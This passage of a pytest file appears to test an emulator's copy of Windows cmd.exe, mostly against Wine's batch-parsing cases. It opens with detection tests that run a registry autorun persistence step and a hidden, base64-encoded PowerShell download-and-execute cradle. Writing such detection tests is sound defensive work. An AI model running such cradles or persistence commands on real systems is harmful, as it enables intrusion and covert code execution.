    assert store.keys[key]["up"] == (1, encoded('"C:\\a b\\x.exe"', True))
    kinds = [event.kind for event in system.engine.events[seen:]]
    assert "persistence" in kinds
    call(
        system, "WinExec", text(system, f"reg delete HKEY_CURRENT_USER{key[4:]} /v up /f", False), 0
    )
    assert "up" not in store.keys[key]

    hidden = base64.b64encode(
        "IEX (New-Object Net.WebClient).DownloadString('x')".encode("utf-16-le")
    )
    seen = len(system.engine.events)
    call(
        system, "WinExec", text(system, f"powershell -nop -w hidden -e {hidden.decode()}", False), 0
    )
    told = {event.kind: event for event in system.engine.events[seen:]}
    assert "DownloadString" in told["decoded command"].detail
    # The decoded text is read as PowerShell too, so the download is one event of several.
    assert "T1105" in {
        event.technique
        for event in system.engine.events[seen:]
        if event.kind == "living off the land"
    }


@pytest.fixture(scope="module")
def land(tmp_path_factory: pytest.TempPathFactory) -> Process:
    """A machine of its own: these commands end processes and delete shadow copies."""
    return machine(tmp_path_factory.mktemp("land"), "emu-pe-x86_64/netwin.O1.exe")[1]


def started(land: Process, line: str) -> None:
    call(land, "WinExec", text(land, line, False), 0)


HOME = "c:\\users\\m.keller"
BATCH = r"""@echo off
set N=two
echo one> %TEMP%\a.txt
echo %N%>> %TEMP%\a.txt
if exist %TEMP%\a.txt (echo yes> b.txt) else (echo no> b.txt)
for %%i in (x y) do echo %%i>> c.txt
for /l %%n in (1,1,3) do echo n%%n>> d.txt
if not defined MISSING echo %N:~0,2%> e.txt
if /i "%N%"=="TWO" echo same> g.txt
goto end
echo skipped> f.txt
:end
type %TEMP%\a.txt > h.txt & del %TEMP%\a.txt
"""


def test_a_batch_file_is_followed_as_cmd_follows_it(land: Process) -> None:
    """Wine: programs/cmd/tests/test_builtins.cmd (set, if, for, goto, redirection)."""
    from ouroboros.emulation.os.windows import winfs

    files = land.store.files  # ty: ignore[unresolved-attribute]
    winfs.write_path(land, HOME + "\\1.bat", BATCH.replace("\n", "\r\n").encode())
    started(land, "cmd.exe /c 1.bat")
    assert files[HOME + "\\b.txt"] == b"yes\r\n"
    assert files[HOME + "\\c.txt"] == b"x\r\ny\r\n"
    assert files[HOME + "\\d.txt"] == b"n1\r\nn2\r\nn3\r\n"
    assert files[HOME + "\\e.txt"] == b"tw\r\n"
    assert files[HOME + "\\g.txt"] == b"same\r\n"
    assert files[HOME + "\\h.txt"] == b"one\r\ntwo\r\n"
    assert HOME + "\\f.txt" not in files
    assert HOME + "\\appdata\\local\\temp\\a.txt" not in files
    # A word that only starts like `for` or `if` is a program's name.
    seen = len(land.engine.events)
    started(land, 'cmd /c forfiles /m 1.bat /c "cmd /c echo @file> i.txt"')
    assert files[HOME + "\\i.txt"] == b'"1.bat"\r\n'
    assert any("forfiles" in event.detail for event in land.engine.events[seen:])


def printed(land: Process, line: str) -> list[str]:
    """The lines `cmd /c line` prints. The blank `cmd` leaves after a command it wrote out
    again for a pipe is not modelled, so the blanks that end a line are dropped."""
    from ouroboros.emulation.os.windows.cmd.command import command_of
    from ouroboros.emulation.os.windows.cmd.line import Session
    from ouroboros.emulation.os.windows.cmd.shell import follow

    session = Session(land, {})  # ty: ignore[invalid-argument-type]
    text = follow(session, command_of(f"cmd /c {line}"))
    return [one.rstrip() for one in text.splitlines()]


# What follows `if 1==1` and `if 1==0`, then what each of the two prints.
ELSES: list[tuple[str, list[str], list[str]]] = [
    ("echo a1 else echo a2", ["a1 else echo a2"], []),
    ("echo b1|echo b2 else echo b3", ["b2 else echo b3"], []),
    ("echo c1&&echo c2 else echo c3", ["c1", "c2 else echo c3"], []),
    ("echo d1||echo d2 else echo d3", ["d1"], []),
    ("echo e1&echo e2 else echo e3", ["e1", "e2 else echo e3"], []),
    ("echo f1 else echo f2|echo f3", ["f3"], []),
    ("echo g1 else echo g2&&echo g3", ["g1 else echo g2", "g3"], []),
    ("echo h1 else echo h2||echo h3", ["h1 else echo h2"], []),
    ("echo i1 else echo i2&echo i3", ["i1 else echo i2", "i3"], []),
    ("echo j1|(echo j2) else echo j3", ["j2"], ["j3"]),
    ("echo k1&&(echo k2) else echo k3", ["k1", "k2"], ["k3"]),
    ("echo l1||(echo l2) else echo l3", ["l1"], ["l3"]),
    ("echo m1&(echo m2) else echo m3", ["m1", "m2"], ["m3"]),
    ("(echo n1) else echo n2|echo n3", ["n1"], ["n3"]),
    ("(echo o1) else echo o2&&echo o3", ["o1"], ["o2", "o3"]),
    ("(echo p1) else echo p2||echo p3", ["p1"], ["p2"]),
    ("(echo q1) else echo q2&echo q3", ["q1"], ["q2", "q3"]),
]  # fmt: skip
# A line, then the words it prints, one to a line. `call fail x` prints x and fails.
PRINTS = {
    # An `else` goes with the nearest `if` that has none.
    "if 1==1 if 2==2 if 3==3 (echo a1) else (echo a2) else echo a3": "a1",
    "if 1==1 if 2==2 if 3==0 (echo b1) else (echo b2) else echo b3": "b2",
    "if 1==1 if 2==0 if 3==3 (echo c1) else (echo c2) else echo c3": "c3",
    "if 1==1 if 2==0 if 3==0 (echo d1) else (echo d2) else echo d3": "d3",
    "if 1==0 if 2==2 if 3==3 (echo e1) else (echo e2) else echo e3": "",
    "if 1==0 if 2==0 if 3==0 (echo h1) else (echo h2) else echo h3": "",
    # Commands that succeed: `&&` binds before `||`, and that before `&`.
    "echo a1&echo a2": "a1 a2",
    "echo b1&&echo b2": "b1 b2",
    "echo c1||echo c2": "c1",
    "echo e1&echo e2&&echo e3": "e1 e2 e3",
    "echo f1&echo f2||echo f3": "f1 f2",
    "echo g1&&echo g2&echo g3": "g1 g2 g3",
    "echo i1&&echo i2||echo i3": "i1 i2",
    "echo j1||echo j2&echo j3": "j1 j3",
    "echo k1||echo k2&&echo k3": "k1",
    "echo l1||echo l2||echo l3": "l1",
    # Commands that fail.
    "call fail a1&call fail a2": "a1 a2",
    "call fail b1&&call fail b2": "b1",
    "call fail c1||call fail c2": "c1 c2",
    "call fail e1&call fail e2&&call fail e3": "e1 e2",
    "call fail f1&call fail f2||call fail f3": "f1 f2 f3",
    "call fail g1&&call fail g2&call fail g3": "g1 g3",
    "call fail h1&&call fail h2&&call fail h3": "h1",
    "call fail i1&&call fail i2||call fail i3": "i1 i3",
    "call fail j1||call fail j2&call fail j3": "j1 j2 j3",
    "call fail k1||call fail k2&&call fail k3": "k1 k2",
    # A group in parentheses is one command.
    "echo b1&(echo b2&&echo b3)": "b1 b2 b3",
    "echo c1&(echo c2||echo c3)": "c1 c2",
    "echo f1&&(echo f2||echo f3)": "f1 f2",
    "echo g1||(echo g2&echo g3)": "g1",
    "call fail k1&(call fail k2&&call fail k3)": "k1 k2",
    "call fail l1&(call fail l2||call fail l3)": "l1 l2 l3",
    "call fail m1&&(call fail m2&call fail m3)": "m1",
    "call fail o1&&(call fail o2||call fail o3)": "o1",
    "call fail p1||(call fail p2&call fail p3)": "p1 p2 p3",
    "call fail q1||(call fail q2&&call fail q3)": "q1 q2",
    # A pipe binds first, and only what its last command prints is seen.
    "echo b1|echo b2": "b2",
    "echo c1&&echo c2|echo c3": "c1 c3",
    "echo d1||echo d2|echo d3": "d1",
    "echo e1&echo e2|echo e3": "e1 e3",
    "echo f1|echo f2&&echo f3": "f2 f3",
    "echo g1|echo g2||echo g3": "g2",
    "echo h1|echo h2&echo h3": "h2 h3",
    "echo i1|echo i2|echo i3": "i3",
    # `for /f` parts a line at each character of `delims`, and only there.
    'for /f "delims=|" %i in ("a|d") do echo %i': "a",
    'for /f "delims=| " %i in ("a d|") do echo %i': "a",
}


@pytest.mark.parametrize(("tail", "held", "otherwise"), ELSES)
def test_else_is_a_word_only_where_a_command_is_over(
    land: Process, tail: str, held: list[str], otherwise: list[str]
) -> None:
    """Wine: programs/cmd/tests/test_builtins.cmd, "chain else": a command's arguments take
    an `else` with them unless a closing parenthesis ended the command."""
    assert printed(land, f"if 1==1 {tail}") == held
    assert printed(land, f"if 1==0 {tail}") == otherwise


def test_a_line_prints_what_cmd_prints(land: Process) -> None:
    """Wine: programs/cmd/tests/test_builtins.cmd, "Testing chains" and the `delims` option
    of `for /f`. Wine's subroutine that prints its argument and fails is a batch file here."""
    from ouroboros.emulation.os.windows import winfs

    winfs.write_path(land, HOME + "\\fail.bat", b"@echo %1\r\n@type nobody.txt\r\n")
    assert {line: " ".join(printed(land, line)) for line in PRINTS} == PRINTS
    assert printed(land, "echo foo ^& echo bar") == ["foo & echo bar"]
    assert printed(land, "echo hell^^o, ^world") == ["hell^o, world"]
    assert printed(land, 'for /f "delims=|" %i in ("a d|") do echo %i') == ["a d"]
    assert printed(land, 'for /f "delims==" %i in ("C r=d|") do echo %i') == ["C r"]
    assert printed(land, 'for /f "delims=" %i in ("foo bar baz") do echo %i') == ["foo bar baz"]


VARIABLES = r"""@echo off
set V=qwerty
echo %V:~0,3%
echo %V:~2,-1%
echo '%V:~-2,3%'
echo '%V:~7%'
echo '%V:~,2%'
echo '%V:~,%'
echo '%V:~2a%'
set W=qwertyQWERTY
echo %W:qw=az%
echo %W:*TY==_%
echo %W:*TY=%
echo %%
echo P%
echo %P
echo %NOBODY%S
echo %ERRORLEVEL%%%
echo %ERRORLEVEL%ERRORLEVEL%
"""


def test_a_variable_is_cut_and_changed_as_cmd_does_it(land: Process) -> None:
    """Wine: programs/cmd/tests/test_builtins.cmd, "Testing variable expansion", "variable
    substrings" and "variable replacements": in a batch file a `%` that opens nothing is
    dropped, and a part of a variable is counted from either end."""
    from ouroboros.emulation.os.windows import winfs

    winfs.write_path(land, HOME + "\\vars.bat", VARIABLES.replace("\n", "\r\n").encode())
    assert printed(land, "vars.bat") == [
        "qwe", "ert", "'ty'", "''", "'qw'", "''", "'V:~2a'",
        "azertyazERTY", "=_QWERTY", "QWERTY",
        "%", "P", "P", "S", "0%", "0ERRORLEVEL",
    ]  # fmt: skip


# A line, the file it writes and what the file then holds.
SENT = [
    (">w1.txt (echo foo)", "w1.txt", b"foo\r\n"),
    (">>w1.txt (echo fooA)", "w1.txt", b"foo\r\nfooA\r\n"),
    ('echo foo13>"w 2.txt"', "w 2.txt", b"foo13\r\n"),
    ('echo foo15>."\\w"3.txt', "w3.txt", b"foo15\r\n"),
    ("echo foo1> w4.txt", "w4.txt", b"foo1\r\n"),
    ("if 1==1 (echo foo2>w5.txt) else echo baz2>w5.txt", "w5.txt", b"foo2\r\n"),
    ("if 1==0 (echo foo5>w6.txt) else echo baz5>w6.txt", "w6.txt", b"baz5\r\n"),
    ("if 1==0 (echo foo8 1>w7.txt) else echo baz8>w8.txt", "w8.txt", b"baz8\r\n"),
    # The blank that ends a redirection's file name goes to the command: Wine expects
    # `foo@space@` here, and `foo` when the commands are on lines of their own.
    ("if 1==1 (echo foo>w9.txt & echo baz)", "w9.txt", b"foo \r\n"),
    ("(if 1==1 (echo A) else echo B) > w10.txt", "w10.txt", b"A\r\n"),
    ("(if 1==0 (echo A) else echo B) > w11.txt", "w11.txt", b"B\r\n"),
]


def test_output_is_sent_where_the_line_says(land: Process) -> None:
    """Wine: programs/cmd/tests/test_builtins.cmd, "Testing redirection operators": before
    a group or after a command, a quoted name, a digit that belongs to the text, and the
    side of an `if` that was not taken writing nothing."""
    files = land.store.files  # ty: ignore[unresolved-attribute]
    for line, name, held in SENT:
        started(land, f"cmd /c {line}")
        assert files[f"{HOME}\\{name}"] == held, line
    assert HOME + "\\w7.txt" not in files
    assert printed(land, "if 1==1 (echo foo3) else echo baz3>w12.txt") == ["foo3"]
    assert HOME + "\\w12.txt" not in files


def shown(land: Process, line: str) -> list[str]:
    """The lines `cmd /c line` prints, each exactly as it stands."""
    from ouroboros.emulation.os.windows.cmd.command import command_of
    from ouroboros.emulation.os.windows.cmd.line import Session
    from ouroboros.emulation.os.windows.cmd.shell import follow

    session = Session(land, {})  # ty: ignore[invalid-argument-type]
    return follow(session, command_of(f"cmd /c {line}")).split("\r\n")[:-1]


def batch(land: Process, name: str, lines: str) -> list[str]:
    """What a batch file of these lines prints with `echo` off, each line exactly as it
    stands. `@tab@` and `@space@` are a tab and a blank, as Wine's tests write them."""
    from ouroboros.emulation.os.windows import winfs

    text = "@echo off\n" + lines.replace("@tab@", "\t").replace("@space@", " ")
    winfs.write_path(land, f"{HOME}\\{name}", text.replace("\n", "\r\n").encode())
    return shown(land, name)


ECHOES = """\
echo word
echo 'singlequotedword'
echo "doublequotedword"
@echo at-echoed-word
echo "/?"
echo.
echo .
echo.word
echo .word
echo:
echo :
echo:word
echo :word
echo/
echo /
echo/word
echo /word
echo on again
echo word@space@
echo word@space@@space@
 echo word
echo@tab@word
echo@tab@word @tab@
echo@tab@word@tab@@space@
@tab@echo word
echo @tab@word
echo  @tab@word
echo@tab@@tab@word
echo(3
echo foo>w13.txt
type w13.txt
echo foo 1> w13.txt
type w13.txt
echo foo@tab@1> w13.txt
type w13.txt
echo foo 1>@tab@w13.txt
type w13.txt
echo foo@tab@1>@tab@w13.txt
type w13.txt
echo foo1> w13.txt
type w13.txt
echo foo>w14.txt
echo foo >>w14.txt
type w14.txt
"""


def test_echo_prints_its_text_as_it_stands(land: Process) -> None:
    """Wine: programs/cmd/tests/test_builtins.cmd, "Testing 'echo' [OFF]", "stdout
    redirection" and "stdout appending": the one blank or mark after `echo` is dropped,
    and every other blank is printed, those before a redirection and at the line's end
    too."""
    assert batch(land, "echoes.bat", ECHOES) == [
        "word", "'singlequotedword'", '"doublequotedword"', "at-echoed-word", '"/?"',
        "", ".", "word", ".word", "", ":", "word", ":word", "", "/", "word", "/word",
        "on again", "word ", "word  ", "word", "word", "word \t", "word\t ", "word",
        "\tword", " \tword", "\tword", "3",
        "foo", "foo ", "foo\t", "foo ", "foo\t", "foo1", "foo", "foo ",
    ]  # fmt: skip


# What `for /f` gives its variables of the words `a b c d e f g`, by what `tokens=` asks.
TOKENS = {
    "": "h=%h i=a j=%j k=%k l=%l m=%m n=%n o=%o",
    "tokens=2": "h=%h i=b j=%j k=%k l=%l m=%m n=%n o=%o",
    "tokens=1,3,5-7": "h=%h i=a j=c k=e l=f m=g n=%n o=%o",
    # A star is the rest of the line, and the order asked in does not matter.
    "tokens=1,5*": "h=%h i=a j=e k=f g l=%l m=%m n=%n o=%o",
    "tokens=1,2,3*": "h=%h i=a j=b k=c l=d e f g m=%m n=%n o=%o",
    "tokens=3,2,1*": "h=%h i=a j=b k=c l=d e f g m=%m n=%n o=%o",
    # A word asked for twice still has a variable emptied for it, and stops the star.
    "tokens=1,2,1*": "h=%h i=a j=b k= l= m=%m n=%n o=%o",
    "tokens=1,1,3*": "h=%h i=a j=c k= l= m=%m n=%n o=%o",
    "tokens=3,2,3*": "h=%h i=b j=c k= l= m=%m n=%n o=%o",
    "tokens=1,1,1,2*": "h=%h i=a j=b k= l= m= n=%n o=%o",
    "tokens=1-2,1-2,1-2": "h=%h i=a j=b k= l= m= n= o=%o",
    # A range that runs backwards asks for nothing.
    "tokens=1-3,5": "h=%h i=a j=b k=c l=e m=%m n=%n o=%o",
    "tokens=3-1,5": "h=%h i=e j=%j k=%k l=%l m=%m n=%n o=%o",
}

# A line `for /f` prints for, and what it prints.
CUTS = {
    'for /f "tokens=6,9*" %i in ("a b c d e f g h i j k l m  n;;==  o p") do echo %i %j %k': [
        "f i j k l m  n;;==  o p"
    ],
    '(for /f "tokens=1,2*,4" %i in ("a b c d e f g") do echo %i) || echo failure %i': [
        "failure %i"
    ],
    '(for /f "tokens=1-32" %A in ("a b c d e f g") do echo %A) || echo failure %A': ["failure %A"],
    # The variables after the one named are the characters that follow it.
    'for /f "tokens=1-20" %} in ("a b c d e f g") do echo ^}=%^} ^~=%^~': ["}=a ~=b"],
    'FOR /F "tokens=*"  %A IN (three.txt) DO @echo 1:%A,%B': ["1:3.14,%B"],
    'FOR /F "tokens=1*" %A IN (three.txt) DO @echo 2:%A,%B': ["2:3.14,"],
    'FOR /F "tokens=2*" %A IN (three.txt) DO @echo 3:%A,%B': [],
    'FOR /F "tokens=1,*\tdelims=." %A IN (three.txt) DO @echo 4:%A,%B': ["4:3,14"],
    # Nothing ends a line unless `eol=` names it, and then only as a line's first character.
    'for /f "eol=@" %i in ("    ad") do echo %i': ["ad"],
    'for /f "eol=@" %i in (" z@y") do echo %i': ["z@y"],
    'for /f "eol=|" %i in ("a|d") do echo %i': ["a|d"],
    'for /f "eol=@" %i in ("@y") do echo %i': [],
    'for /f "eol==" %i in ("=y") do echo %i': [],
    # `skip=` is a number as C writes one.
    'for /f "skip=2" %i in (abc.txt) do echo %i': ["c"],
    'for /f "skip=2\t" %i in (abc.txt) do echo %i': ["c"],
    'for /f "skip=3" %i in (abc.txt) do echo %i': [],
    'for /f "skip=02" %i in (abc.txt) do echo %i': ["c"],
    'for /f "skip=0x2" %i in (abc.txt) do echo %i': ["c"],
    'for /f "skip=1" %i in ("skipme") do echo %i': [],
}


def test_for_f_gives_its_variables_the_words_asked_for(land: Process) -> None:
    """Wine: programs/cmd/tests/test_builtins.cmd, "for /F": the "tokens= option", "eol
    option" and "skip option" rows, on the command line and so with one `%`."""
    from ouroboros.emulation.os.windows import winfs

    winfs.write_path(land, HOME + "\\three.txt", b"3.14\r\n")
    winfs.write_path(land, HOME + "\\abc.txt", b"a \r\nb \r\nc \r\n")
    show = "echo h=%h i=%i j=%j k=%k l=%l m=%m n=%n o=%o"
    given = {
        asked: shown(land, f'for /f "{asked}" %i in ("a b c d e f g") do {show}')
        for asked in TOKENS
    }
    assert given == {asked: [line] for asked, line in TOKENS.items()}
    assert {line: shown(land, line) for line in CUTS} == CUTS


# A loop over a set, and what it prints.
SETS = {
    "for %i in (A B C) do echo %i": ["A", "B", "C"],
    # The case of a variable's name matters.
    "for %i in (A B C) do echo %I": ["%I", "%I", "%I"],
    "for %i in (A B C) do echo %j": ["%j", "%j", "%j"],
    # A set's members are parted by commas too, and by tabs.
    "for %i in (1,4,1) do echo %i": ["1", "4", "1"],
    "for %i in (A, B,C) do echo %i": ["A", "B", "C"],
    "for %i in  (X) do echo %i": ["X"],
    "for\t%i in  (X2) do echo %i": ["X2"],
    "for %i in\t(X3) do echo %i": ["X3"],
    "for %i in (\t foo\t) do echo %i": ["foo"],
    "for\t %i in\t(\tM) do echo %i": ["M"],
    "for %i\tin (X)\tdo\techo %i": ["X"],
    "for\t %j in\t(\tM, N, O\t) do echo %j": ["M", "N", "O"],
    # Only double quotes keep a member together.
    "for %i in (`echo A B`) do echo %i": ["`echo", "A", "B`"],
    "for %i in ('echo A B') do echo %i": ["'echo", "A", "B'"],
    'for %i in ("echo A B") do echo %i': ['"echo A B"'],
    'for %i in ("A B" C) do echo %i': ['"A B"', "C"],
}

LOOPS = """\
mkdir wild
cd wild
mkdir foo
mkdir bar
mkdir baz
mkdir pop
echo > bazbaz
echo > notbaz
for %%i in (ba*) do echo %%i
for %%i in ("ba*" "ba?baz" "notbaz") do echo %%i
echo something>pop\\bar1
echo something>pop\\bar2.txt
echo something>pop\\bar3
for %%f in (pop\\ba*) do ( call echo %%f )
for /d %%i in (baz foo bar) do echo %%i 2>&1
for /d %%i in (bazb*) do echo %%i 2>&1
for /d %%i in (PASSED) do echo %%i
for /d %%i in (xxx) do (
  echo %%i - Should be xxx
  echo Expected second line
)
for /d %%i in (FAILED?) do echo %%i 2>&1
for %%a in ("f"
"g"
"h"
) do if #==# (echo %%a)
for %%i in (X) do (
    for %%j in (Y) do (
        echo %%i %%j))
for %%i in (X) do (
    for %%I in (Y) do (
        echo %%i %%I))
for %%i in (A B) do (
    for %%j in (C D) do (
        echo %%i %%j))
set "WINE_ARGS= -foo=bar -x=y"
:test_for_loop_params_parse
for /F "tokens=1,* delims= " %%a in ("%WINE_ARGS%") do (
    for /F "tokens=1,2 delims==" %%1 in ("%%a") do (
        echo inner argument {%%1, %%2}
    )
    set "WINE_ARGS=%%b"
    goto :test_for_loop_params_parse
)
for /f %%i IN ("hello") DO (
   REM foo|echo ERROR unexpected execution 1
   @REM foo|echo ERROR unexpected execution 2
   @     REM foo|echo ERROR unexpected execution 3
)
"""


def test_a_loop_takes_its_set_as_cmd_parts_it(land: Process) -> None:
    """Wine: programs/cmd/tests/test_builtins.cmd, "Testing for": "plain FOR", "basic
    wildcards", "wildcards in subdirs", "for /d", "nesting if/for", "imbricated FORs",
    "nested FORs and args tempering" and "rems inside for loops". A pattern gives the
    files it names, with the directory it was written with; `for /d` gives a word back
    as it is; a digit names a variable; and `rem` takes the rest of its line."""
    assert {line: shown(land, line) for line in SETS} == SETS
    assert batch(land, "loops.bat", LOOPS) == [
        "bazbaz", "bazbaz", "bazbaz", '"notbaz"',
        "pop\\bar1 ", "pop\\bar2.txt ", "pop\\bar3 ",
        "baz ", "foo ", "bar ", "PASSED", "xxx - Should be xxx", "Expected second line",
        '"f"', '"g"', '"h"',
        "X Y", "X Y", "A C", "A D", "B C", "B D",
        "inner argument {-foo, bar}", "inner argument {-x, y}",
    ]  # fmt: skip
    assert shown(land, "rem echo foo & echo bar") == []


COUNTS = """\
for /L %%i in (1,2,0) do echo %%i
for@tab@/L %%i in (1,2,0) do echo %%i
for /L %%i in (1,2,6) do echo %%i
for /l %%i in (1 ,2,6) do echo %%i
for /L %%i in (a,2,3) do echo %%i
for /L %%i in (1,2,-1) do echo %%i
for /L %%i in (-4,-1,-1) do echo %%i
for /L %%i in (1,-2,-2) do echo %%i
for /L %%i in (1,2,a) do echo %%i
echo ErrorLevel %ErrorLevel%
for /L %%i in (1,a,b) do echo %%i
echo ErrorLevel %ErrorLevel%
for /l %%i in (1,1,4) do echo %%i
for /l %%i in (1,2,4) do echo %%i
for /l %%i in (4,-1,1) do echo %%i
for /l %%i in (4,-2,1) do echo %%i
for /l %%i in (1,-1,4) do echo %%i
for /l %%i in (4,1,1) do echo %%i
for /L %%i in (a,2,b) do echo %%i
for /L %%i in (1,1,1) do echo %%i
for /L %%i in (1,-2,-1) do echo %%i
for /L %%i in (-1,-1,-1) do echo %%i
for /L %%i in (1,2, 3) do echo %%i
for /L %%i in (2,2,1) do (
  echo %%i
  echo FAILED
)
for /L %%i in ("1",2,1) do echo %%i
for /L %%i in (-,2,1) do echo %%i
for /L %%i in (--1,2,1) do echo %%i
"""


def test_a_counted_loop_takes_what_is_no_number_as_nothing(land: Process) -> None:
    """Wine: programs/cmd/tests/test_builtins.cmd, "for /L"."""
    assert " ".join(batch(land, "counts.bat", COUNTS)) == (
        "1 3 5 1 3 5 0 2 1 -1 ErrorLevel 0 ErrorLevel 0"
        " 1 2 3 4 1 3 4 3 2 1 4 2 0 1 1 -1 -1 1 3 0 0 0"
    )


LABELS = """\
call :testRoutine :testRoutine
goto :endTestRoutine
:testRoutine
echo bar %1
goto :eof
:endTestRoutine
call :testRoutineArgs foo
call :testRoutineArgs foo bar
call :testRoutineArgs foo ""
call :testRoutineArgs ""  bar
call :testRoutineArgs foo ''
call :testRoutineArgs ''  bar
goto :endTestRoutineArgs
:testRoutineArgs
echo %1 %2
goto :eof
:endTestRoutineArgs
if a==a goto dest1
echo FAILURE at dest 1
:dest1
echo goto with no leading space worked
if a==a goto :dest1b
echo FAILURE at dest 1b
:dest1b
echo goto with colon and no leading space worked
if b==b goto dest2
echo FAILURE at dest 2
 :dest2
echo goto with a leading space worked
if c==c goto dest3
echo FAILURE at dest 3
@tab@:dest3
echo goto with a leading tab worked
if d==d goto dest4
echo FAILURE at dest 4
:dest4@space@
echo goto with a following space worked
if e==e goto dest5
echo FAILURE at dest 5
:dest5&& echo FAILURE
echo goto with following amphersands worked
if f==f goto dest6
echo FAILURE at dest 6
:dest6>FAILURE.TXT
if exist FAILURE.TXT echo FAILURE at dest 6 as file exists
echo goto with redirections worked
:: some text that is ignored | dir >cmd_output | another test
if exist cmd_output echo FAILURE at dest 6 as file exists
echo Ignoring double colons worked
if g==g goto dest9
echo FAILURE at dest 9
:dest91
echo FAILURE at dest 91
@   :     dest9>rubbish
echo label with mixed whitespace and no echo worked
if h==h goto :dest10:this is ignored
echo FAILURE at dest 10
:dest10:this is also ignored
echo Correctly ignored trailing information
call nowhere.bat
echo dest7 %ERRORLEVEL%
"""

NOWHERE = """\
goto :dest7 foo >nul
echo FAILURE at dest 7 - Should have not found label and issued an error plus ended the batch
::dest7
echo FAILURE at dest 7 - Incorrectly went to label
"""


def test_a_label_is_found_and_called_as_cmd_does_it(land: Process) -> None:
    """Wine: programs/cmd/tests/test_builtins.cmd, "Testing call" ("internal routines")
    and "Testing GOTO": a called label has arguments of its own, as they are written;
    a label's name ends at a blank, a colon or what sends output or joins commands; and
    a label that is nowhere ends the batch file as a failure."""
    from ouroboros.emulation.os.windows import winfs

    winfs.write_path(land, HOME + "\\nowhere.bat", NOWHERE.replace("\n", "\r\n").encode())
    assert batch(land, "labels.bat", LABELS) == [
        "bar :testRoutine", "foo ", "foo bar", 'foo ""', '"" bar', "foo ''", "'' bar",
        "goto with no leading space worked",
        "goto with colon and no leading space worked",
        "goto with a leading space worked",
        "goto with a leading tab worked",
        "goto with a following space worked",
        "goto with following amphersands worked",
        "goto with redirections worked",
        "Ignoring double colons worked",
        "label with mixed whitespace and no echo worked",
        "Correctly ignored trailing information",
        "dest7 1",
    ]  # fmt: skip


# What `set /a` makes of an amount: the lines, and then WINE_foo, WINE_bar and WINE_baz
# as they are left. In a batch file a percent sign is written twice, and a caret keeps
# the character after it out of the line's own reading.
AMOUNTS = [
    # One operator.
    ("set /a WINE_foo=1 +2", "3//"),
    ("set /a WINE_foo=1 +-2", "-1//"),
    ("set /a WINE_foo=1 --2", "3//"),
    ("set /a WINE_foo=2* 3", "6//"),
    ("set /a WINE_foo=-2* -5", "10//"),
    ("set /a WINE_foo=12/3", "4//"),
    ("set /a WINE_foo=13/3", "4//"),
    ("set /a WINE_foo=-13/3", "-4//"),
    ("set /a WINE_foo=5 %% 5", "0//"),
    ("set /a WINE_foo=5 %% 3", "2//"),
    ("set /a WINE_foo=5 %% -3", "2//"),
    ("set /a WINE_foo=-5 %% -3", "-2//"),
    ("set /a WINE_foo=1 ^<^< 0", "1//"),
    ("set /a WINE_foo=1 ^<^< 2", "4//"),
    ("set /a WINE_foo=1 ^<^< -2", "0//"),
    ("set /a WINE_foo=-1 ^<^< -2", "0//"),
    ("set /a WINE_foo=-1 ^<^< 2", "-4//"),
    ("set /a WINE_foo=9 ^>^> 0", "9//"),
    ("set /a WINE_foo=9 ^>^> 2", "2//"),
    ("set /a WINE_foo=9 ^>^> -2", "0//"),
    ("set /a WINE_foo=-9 ^>^> -2", "-1//"),
    ("set /a WINE_foo=-9 ^>^> 2", "-3//"),
    ("set /a WINE_foo=5 ^& 0", "0//"),
    ("set /a WINE_foo=5 ^& 1", "1//"),
    ("set /a WINE_foo=5 ^& 3", "1//"),
    ("set /a WINE_foo=5 ^& 4", "4//"),
    ("set /a WINE_foo=5 ^| 0", "5//"),
    ("set /a WINE_foo=5 ^| 1", "5//"),
    ("set /a WINE_foo=5 ^| 3", "7//"),
    ("set /a WINE_foo=5 ^| 4", "5//"),
    ("set /a WINE_foo=5 ^^ 0", "5//"),
    ("set /a WINE_foo=5 ^^ 1", "4//"),
    ("set /a WINE_foo=5 ^^ 3", "6//"),
    ("set /a WINE_foo=5 ^^ 4", "1//"),
    # Which operator goes first, and groups.
    ("set /a WINE_foo=4 + 2*3", "10//"),
    ("set /a WINE_foo=(4+2)*3", "18//"),
    ("set /a WINE_foo=4 * 3/5", "2//"),
    ("set /a WINE_foo=(4 * 3)/5", "2//"),
    ("set /a WINE_foo=4 * 5 %% 4", "0//"),
    ("set /a WINE_foo=4 * (5 %% 4)", "4//"),
    ("set /a WINE_foo=3 %% (5 + 8 %% 3 ^^ 2)", "3//"),
    ("set /a WINE_foo=3 %% (5 + 8 %% 3 ^^ -2)", "3//"),
    ("set /a WINE_foo=10*5/2", "25//"),
    ("set /a WINE_foo=5/2*10", "20//"),
    ("set /a WINE_foo=10/5/2", "1//"),
    ("set /a WINE_foo=5%%2*4", "4//"),
    ("set /a WINE_foo=10-5+2", "7//"),
    ("set /a WINE_foo=1^<^<4^>^>1", "8//"),
    # Numbers in other bases, and amounts in a row.
    ("set /a WINE_foo=0xf + 3", "18//"),
    ("set /a WINE_foo=0xF + 3", "18//"),
    ("set /a WINE_foo=015 + 2", "15//"),
    ("set /a WINE_foo=3, 8+3,0", "3//"),
    # Variables, and each `op=`.
    ("set /a WINE_foo=WINE_bar=3, WINE_bar+1", "3/3/"),
    ("set /a WINE_foo=WINE_bar=3, WINE_bar+=1", "3/4/"),
    ("set /a WINE_foo=WINE_bar=3, WINE_baz=1, WINE_baz+=WINE_bar, WINE_baz", "3/3/4"),
    ("set WINE_bar=3\nset /a WINE_foo=WINE_bar*= WINE_bar", "9/9/"),
    ("set /a WINE_foo=WINE_whateverNonExistingVar", "0//"),
    ("set WINE_bar=4\nset /a WINE_foo=WINE_whateverNonExistingVar + WINE_bar", "4/4/"),
    ("set WINE_bar=4\nset /a WINE_foo=WINE_bar -= WINE_bar + 7", "-7/-7/"),
    ("set WINE_bar=-7\nset /a WINE_foo=WINE_bar /= 3 + 2", "-1/-1/"),
    ("set /a WINE_foo=WINE_bar=5, WINE_bar %%=2", "5/1/"),
    ("set WINE_bar=1\nset /a WINE_foo=WINE_bar ^<^<= 2", "4/4/"),
    ("set WINE_bar=4\nset /a WINE_foo=WINE_bar ^>^>= 2", "1/1/"),
    ("set WINE_bar=1\nset /a WINE_foo=WINE_bar ^&= 2", "0/0/"),
    ("set /a WINE_foo=WINE_bar=5, WINE_bar ^|= 2", "5/7/"),
    ("set /a WINE_foo=WINE_bar=5, WINE_bar ^^= 2", "5/7/"),
    ("set WINE_baz=4\nset /a WINE_foo=WINE_bar=19, WINE_bar %%= 4 + (WINE_baz %%= 7)", "19/3/4"),
    ("set WINE_foo=5\nset /a WINE_bar=WINE_foo=6", "6/6/"),
